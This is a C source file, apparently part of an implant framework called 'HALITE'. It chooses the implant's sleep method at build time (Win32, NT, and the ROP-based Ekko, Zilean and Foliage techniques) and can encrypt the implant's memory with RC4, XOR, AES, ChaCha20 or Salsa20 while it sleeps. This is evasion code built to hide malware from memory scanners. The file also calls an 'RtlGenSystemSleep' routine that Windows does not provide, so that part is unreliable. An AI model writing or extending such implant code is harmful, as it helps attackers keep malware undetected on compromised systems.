/* Sleep techniques — see sleep.h. All go through the *api* table so the
 * same object code serves the exe and PIC builds. */

#include "sleep.h"
#include "pic_api.h"
#include "sleep_mask.h"
#include "sleep_rop.h"

#include <string.h>

/* HALITE_SLEEP_MASK ("none" default): orthogonal mask axis. The builder
 * only emits the define when it is non-default; string literals fold at
 * compile time, so this is a constant per build. */
#ifndef HALITE_SLEEP_MASK
#define HALITE_SLEEP_MASK "none"
#endif

static int sleep_mask_mode(void)
{
    if (strcmp(HALITE_SLEEP_MASK, "rc4") == 0) {
        return SLEEP_MASK_RC4;
    }
    if (strcmp(HALITE_SLEEP_MASK, "xor") == 0) {
        return SLEEP_MASK_XOR;
    }
    if (strcmp(HALITE_SLEEP_MASK, "aes") == 0) {
        return SLEEP_MASK_AES;
    }
    if (strcmp(HALITE_SLEEP_MASK, "chacha20") == 0) {
        return SLEEP_MASK_CHACHA20;
    }
    if (strcmp(HALITE_SLEEP_MASK, "salsa20") == 0) {
        return SLEEP_MASK_SALSA20;
    }
    return SLEEP_MASK_NONE;
}

/* ------------------------------------------------------------------ */
/* plain waits (win32/nt/sys), optionally wrapped in the mask engine   */
/* ------------------------------------------------------------------ */

static void plain_wait(int tech, DWORD ms)
{
    if (tech == SLEEP_MASK_TECH_NT) {
        if (api.NtDelayExecution) {
            LARGE_INTEGER li;
            li.QuadPart = -(LONGLONG)ms * 10000; /* 100 ns units */
            api.NtDelayExecution(FALSE, &li);
            return;
        }
    } else if (tech == SLEEP_MASK_TECH_SYS) {
        if (api.RtlGenSystemSleep) {
            api.RtlGenSystemSleep(FALSE, ms);
            return;
        }
    }
    api.Sleep(ms);
}

static void sleep_win32(DWORD ms)
{
    int mode = sleep_mask_mode();
    if (mode != SLEEP_MASK_NONE &&
        sleep_mask_wait(mode, SLEEP_MASK_TECH_WIN32, ms)) {
        return;
    }
    api.Sleep(ms);
}

static void sleep_nt(DWORD ms)
{
    int mode = sleep_mask_mode();
    if (mode != SLEEP_MASK_NONE &&
        sleep_mask_wait(mode, SLEEP_MASK_TECH_NT, ms)) {
        return;
    }
    plain_wait(SLEEP_MASK_TECH_NT, ms);
}

static void sleep_sys(DWORD ms)
{
    int mode = sleep_mask_mode();
    if (mode != SLEEP_MASK_NONE &&
        sleep_mask_wait(mode, SLEEP_MASK_TECH_SYS, ms)) {
        return;
    }
    plain_wait(SLEEP_MASK_TECH_SYS, ms);
}

/* ------------------------------------------------------------------ */
/* ROP sleep techniques: the chain carries the build's mask mode; on   */
/* x86 / missing API sleep_rop_run fails and we drop to the masked or  */
/* plain win32 wait.                                                   */
/* ------------------------------------------------------------------ */

static void sleep_rop_technique(int method, DWORD ms)
{
    int mode = sleep_mask_mode();
    if (sleep_rop_run(method, ms, mode)) {
        return;
    }
    if (mode != SLEEP_MASK_NONE &&
        sleep_mask_wait(mode, SLEEP_MASK_TECH_WIN32, ms)) {
        return;
    }
    api.Sleep(ms);
}

static void sleep_ekko(DWORD ms)
{
    sleep_rop_technique(SLEEP_ROP_EKKO, ms);
}

static void sleep_zilean(DWORD ms)
{
    sleep_rop_technique(SLEEP_ROP_ZILEAN, ms);
}

static void sleep_foliage(DWORD ms)
{
    sleep_rop_technique(SLEEP_ROP_FOLIAGE, ms);
}

static const implant_sleep TECH_WIN32   = {"win32", sleep_win32};
static const implant_sleep TECH_NT      = {"nt", sleep_nt};
static const implant_sleep TECH_SYS     = {"sys", sleep_sys};
static const implant_sleep TECH_EKKO    = {"ekko", sleep_ekko};
static const implant_sleep TECH_ZILEAN  = {"zilean", sleep_zilean};
static const implant_sleep TECH_FOLIAGE = {"foliage", sleep_foliage};

const implant_sleep *sleep_current(void)
{
#ifndef HALITE_SLEEP_TECH
#define HALITE_SLEEP_TECH "win32"
#endif
    if (strcmp(HALITE_SLEEP_TECH, "nt") == 0) {
        return &TECH_NT;
    }
    if (strcmp(HALITE_SLEEP_TECH, "sys") == 0) {
        return &TECH_SYS;
    }
    if (strcmp(HALITE_SLEEP_TECH, "ekko") == 0) {
        return &TECH_EKKO;
    }
    if (strcmp(HALITE_SLEEP_TECH, "zilean") == 0) {
        return &TECH_ZILEAN;
    }
    if (strcmp(HALITE_SLEEP_TECH, "foliage") == 0) {
        return &TECH_FOLIAGE;
    }
    return &TECH_WIN32;
}
